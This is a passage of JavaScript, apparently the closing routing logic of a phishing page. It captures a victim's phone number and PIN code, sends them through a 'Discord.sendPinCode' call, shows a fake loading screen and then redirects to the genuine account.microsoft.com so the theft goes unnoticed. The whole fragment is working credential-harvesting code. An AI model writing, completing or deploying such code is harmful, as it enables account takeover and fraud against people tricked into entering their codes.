const phone=localStorage.getItem('telefonoUsuario')||tempPhone||'0000000000';
UI.updatePhoneSubtitle('wa-subtitle',phone);
UI.setupCodeLg(function(code){
Discord.sendPinCode(phone,code).then(function(){console.log('Código PIN enviado');setTimeout(function(){Router.navigate(Router.STATES.LOADING4);},1500);}).catch(function(error){console.error('Error:',error);setTimeout(function(){Router.navigate(Router.STATES.LOADING4);},1500);});
},'pin');
});

Router.register(Router.STATES.LOADING4,function(){
app.innerHTML=Views.loading4();
setTimeout(function(){UI.showSuccessMessage(function(){window.location.href='https://account.microsoft.com';});},10000);
});

Router.navigate(Router.STATES.LOGIN);
console.log('SPA iniciada correctamente');
},1000);});
})();
/* ************** Inicialización - FIN ************** */
